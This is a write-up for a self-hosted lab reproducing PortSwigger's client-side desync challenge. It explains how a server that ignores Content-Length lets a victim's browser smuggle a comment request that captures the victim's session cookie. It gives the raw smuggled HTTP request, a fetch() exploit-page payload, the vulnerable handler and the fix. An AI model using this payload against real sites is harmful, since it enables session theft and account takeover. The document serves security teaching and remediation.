# Client-side desync (EXPERT)

White-box reimplementation of the PortSwigger Web Security Academy lab
**"Client-side desync"** — a browser-powered HTTP request smuggling attack
where the *victim's own browser* desyncs its keep-alive connection because the
server ignores `Content-Length` on a redirect endpoint.

Source: PortSwigger Web Security Academy —
[Client-side desync](https://portswigger.net/web-security/request-smuggling/browser/client-side-desync)

## 1. TL;DR — run it

```bash
cd Advanced-topics/http-request-smuggling/client-side-desync
docker compose up --build
# vulnerable server on :6500, patched server on :6501

# verify the full attack chain (pure stdlib Python, no deps):
py tests/verify_client_side_desync.py     # -> RESULT: SOLVED (10 passed, 0 failed)
```

## 2. The challenge

The lab site is a blog. The server redirects `GET /` → `/en`. Some endpoints
ignore the `Content-Length` header on incoming requests — if you send
`POST /` with `Content-Length: 50` but an empty body, the server responds
immediately instead of waiting for 50 bytes. Any bytes you *do* send after
the headers are parsed as the **next request** on the same keep-alive
connection — a **client-side desync**.

Goal: make a victim's browser issue a request whose prefix is captured by a
blog-comment gadget, leaking the victim's `session` cookie, then use the
stolen cookie to open `/en/my-account`.

## 3. Step-by-step solution (mirrors the official one)

1. **Find the desync vector.** `POST /` with `Content-Length: 1+` and an
   empty body returns `302` immediately — the server never read the body.
2. **Smuggle a prefix.** On one keep-alive connection, send:

   ```
   POST / HTTP/1.1
   Host: localhost
   Content-Length: <len of prefix>
   Connection: keep-alive

   POST /en/post/comment HTTP/1.1
   Host: localhost
   Cookie: session=<attacker>
   Content-Length: 300            <-- large enough to swallow the follow-up
   Content-Type: application/x-www-form-urlencoded
   Connection: keep-alive

   csrf=...&postId=1&name=...&comment=
   ```

   The server answers the outer `POST /` with `302` and parses the prefix as
   the next request: a comment POST whose declared body is 300 bytes.
3. **Victim follow-up.** The victim's browser then issues `GET /en` on the
   same connection. Those bytes land **inside** the 300-byte comment body —
   so the stored comment contains the victim's request line + `Cookie:` header.
4. **In a real browser** this is driven by `fetch()` from an exploit page:

   ```js
   fetch('/', {method:'POST', body:'POST /en/post/comment HTTP/1.1\r\n...\r\n\r\ncsrf=...&comment=', mode:'cors', credentials:'include'})
     .catch(() => fetch('/capture-me', {mode:'no-cors', credentials:'include'}));
   ```

   The `cors` mode deliberately triggers a CORS error so the browser does
   *not* follow the redirect, and `catch()` fires the follow-up request on
   the same connection. (Our test simulates this in pure HTTP.)
5. **Read the leak.** Attacker opens `/en/post?postId=1` — the comment shows
   `GET /en HTTP/1.1 ... Cookie: session=<victim>`.
6. **Use the cookie.** `GET /en/my-account` with the victim's session cookie
   → account page → **lab solved**.

## 4. White-box: where the bug is in the code

`server.py` — the vulnerable handler for `POST /`:

```python
def do_POST(self):
    ...
    if path == '/':
        # VULN: responds WITHOUT reading the declared body.
        # self._read_body_cl() is never called here.
        self._send(302, '', extra=[('Location', '/en')])
        return
```

Because the body is never consumed, whatever the client sent after the
headers stays in the socket buffer and is parsed as the next request —
the desync. The comment gadget (`/en/post/comment`) stores raw bytes when
no `comment` field is present, which is what turns the desync into a
cookie leak.

`secure-server.py` — the fix: `do_POST` on `/` calls `self._read_body_cl()`
before responding, so the declared body is always consumed and the
connection stays in sync. Comments are also HTML-escaped.

## 5. How to fix

* **Always read (or explicitly reject) the request body** before responding,
  regardless of the endpoint. Never assume an endpoint "has no body".
* Reject requests where `Content-Length` disagrees with what the parser
  actually expects, or close the connection instead of keep-alive when in
  doubt.
* HTML-escape anything reflected from user input (the comment body here).
* In general: treat `Content-Length` as untrusted. If the server does not
  need a body for an endpoint, respond `411 Length Required` or read and
  discard it.

## 6. Learning checklist

- [ ] Client-side desync = the *browser's* connection desyncs, not a proxy's.
- [ ] `fetch()` with `mode:'cors'` + `credentials:'include'` reuses the
       browser's keep-alive connection — this is the delivery vehicle.
- [ ] Deliberate CORS error + `.catch()` keeps the attack on one connection.
- [ ] A "gadget" endpoint that reflects/stores raw request bytes turns a
       desync into data exfiltration.
- [ ] Server must consume the body per `Content-Length` on *every* endpoint.

---
*White-box reimplementation for the [PortSwigger Labs write-ups](../../../README.md). Source: PortSwigger Web Security Academy — [Client-side desync](https://portswigger.net/web-security/request-smuggling/browser/client-side-desync).*
